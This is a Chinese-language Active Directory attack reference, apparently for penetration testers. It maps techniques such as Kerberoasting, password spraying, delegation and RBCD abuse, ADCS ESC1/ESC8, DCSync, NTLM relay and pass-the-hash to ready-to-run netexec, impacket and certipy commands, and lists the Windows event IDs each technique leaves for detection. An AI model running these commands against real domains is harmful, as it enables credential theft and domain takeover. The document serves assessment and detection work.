# AD 路径对照表

本表把「技术」写成可执行的四元组：前提是否成立 → 用什么命令 → 留下什么事件 → 怎么判定成功。术语沿用公开 ADCS 术语（ESC1–ESC8），判定条件为自行整理。

## 关键前提速查

| 前提 | 检查位置 | 一句话判断 |
|---|---|---|
| 域内可认证 | `nxc smb DC -u USER -p PASS -d DOMAIN` | 出现 `[+]` 即成立 |
| Kerberos 可用 | `impacket-getTGT DOMAIN/USER:PASS` | 拿到 `.ccache` 即成立 |
| LDAP 可读 | `nxc ldap DC -u USER -p PASS -d DOMAIN --users` | 能列用户即成立 |
| SMB 未签名 | `nxc smb SUBNET --gen-relay-list relay.txt` | 出现在列表里即成立 |
| NTLM 未禁 | 中继后 4624 类型 3 成功 | 出现 `STATUS_NOT_SUPPORTED` 即被禁 |
| 机器账号配额 | `nxc ldap ... --query "(objectClass=domain)" ms-DS-MachineAccountQuota` | 大于 0 才可自建机器账号 |

## 技术 → 前提 → 命令 → 事件

| 技术 | 前提 | 命令 | 主要事件 ID |
|---|---|---|---|
| 用户/组枚举 | LDAP 可读 | `nxc ldap DC -u USER -p PASS -d DOMAIN --users --groups` | 4662、1644（诊断开启时） |
| SPN 枚举 | LDAP 可读 | `nxc ldap DC -u USER -p PASS -d DOMAIN --query "(servicePrincipalName=*)" sAMAccountName servicePrincipalName` | 4662、1644 |
| BloodHound 采集 | LDAP 可读 | `nxc ldap DC -u USER -p PASS -d DOMAIN --bloodhound --collection All` | 4662、4624 类型 3 |
| Kerberoast | 目标账号有 SPN、非 gMSA、口令可破 | `impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip DC -request` | 4769（etype 0x17） |
| AS-REP roast | 目标 `DONT_REQ_PREAUTH` 成立 | `impacket-GetNPUsers DOMAIN/USER:PASS -dc-ip DC -request` | 4768（PreAuth 0） |
| 口令喷洒 | 无锁定策略或阈值宽 | `nxc smb SUBNET -u users.txt -p 'Spring2026!' -d DOMAIN` | 4771、4625 |
| 无约束委派 | 目标 `TRUSTED_FOR_DELEGATION`、已拿其本地管理员 | `impacket-getST -spn HOST/TARGET -impersonate administrator DOMAIN/SVC:PASS` | 4624 类型 3、4768 |
| 约束委派 | `msDS-AllowedToDelegateTo` 非空 | `impacket-getST -spn SERVICE/TARGET -impersonate administrator` | 4769（Transited Services 非空） |
| RBCD | 目标对象可写、机器账号配额 > 0 | `impacket-rbcd -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write` | 4742、5136 |
| ESC1 | 模板 `ENROLLEE_SUPPLIES_SUBJECT` + 客户端认证 EKU + 可注册 | `certipy req -template TEMPLATE -upn administrator@DOMAIN` | 4886、4887 |
| ESC8 | CA 有 HTTP 注册 + 允许 NTLM | `impacket-ntlmrelayx -t http://CA/certsrv/certfnsh.asp --adcs` | IIS 日志、4887、4624 类型 3 |
| WriteDACL | 对目标对象有 `WriteDacl` | `impacket-dacledit -action write -rights FullControl` | 5136（nTSecurityDescriptor）、4662 |
| ForceChangePassword | 对目标有 `User-Force-Change-Password` | `net rpc password TARGET_USER -U 'DOMAIN/USER%PASS' -S DC` | 4724 |
| DCSync | 三项复制权限齐备 | `impacket-secretsdump DOMAIN/USER:PASS@DC -just-dc-ntlm` | 4662（复制 GUID） |
| 强制认证 | 目标未打补丁或 EFSRPC/spoolss 可达 | `impacket-PetitPotam -u USER -p PASS -d DOMAIN TARGET DC` | 5156/5158（出站）、4624 类型 3 |
| NTLM relay | 目标未签 SMB / 终点允许 NTLM | `impacket-ntlmrelayx -tf relay.txt -smb2support` | 4624（NTLM）、5145 |
| PtH | 已拿到 NT hash | `nxc smb TARGET -u USER -H NTHASH -x whoami` | 4624（类型 3、KeyLength 0） |
| PtT | 已有 `.ccache` | `export KRB5CCNAME=USER.ccache; impacket-psexec -k -no-pass TARGET` | 4768、4624 |
| WMI 执行 | 目标 135 可达、账号有远程权限 | `impacket-wmiexec DOMAIN/USER@TARGET -hashes :NTHASH` | 4688（WmiPrvSE 子进程） |
| WinRM 执行 | 5985/5986 可达 | `evil-winrm -i TARGET -u USER -H NTHASH` | 4688（wsmprovhost） |
| psexec | 445 + 管理员共享 | `impacket-psexec DOMAIN/USER@TARGET -hashes :NTHASH` | 7045、4697、5140 |

## 链的组合方式

单点技术很少直接给到域控，真实路径是几段接起来的。最常见的三段式是：先靠 Kerberoast 或 AS-REP 拿一个小权限服务账号，再用它的写权限去改某个对象的 DACL，最后借 ADCS 或 DCSync 收尾。第二段的关键不是权限名，而是「这个权限落在谁身上」——同一个 `GenericWrite` 落在普通用户和落在域控计算机对象上，价值差一个数量级。

组合时按先决条件排序，不要按工具顺手程度排序：每加一段就回头确认上一段是否真的成立（比如 Kerberoast 破出的账号是否真有对目标的写权限），否则会在报告里写出无法复现的长链。

## 事件 ID 反查

看到下面这些，反推可能正在发生什么，用于自查与写检测建议：

- 4768 `Pre-Authentication Type = 0`：AS-REP roast。
- 4769 `Ticket Encryption Type = 0x17` 且 `Service Name` 不是 `krbtgt`：Kerberoast；`Transited Services` 非空：S4U。
- 4662 且 `Properties` 含 `1131f6aa-…`/`1131f6ad-…`/`89e95b76-…`：DCSync。
- 4624 类型 3 + `Authentication Package: NTLM` + `Key Length: 0`：PtH。
- 4724：他人重置密码；4720/4722/4738：账号被创建/启用/修改。
- 4742：计算机对象被改（RBCD 常见落点）；5136：对象属性被改（含安全描述符）。
- 7045/4697：服务被安装（psexec 类工具）。
- 4886/4887/4888：证书请求/颁发/拒绝；4899/4900：模板或其安全描述符变动。

## 判定纪律

先用最小动作确认前提，再执行利用；每一步都保存命令与原始回显。技术成立但前提缺一项时，写「前置不成立」而不是「不存在漏洞」——两者对修复建议的含义完全不同。
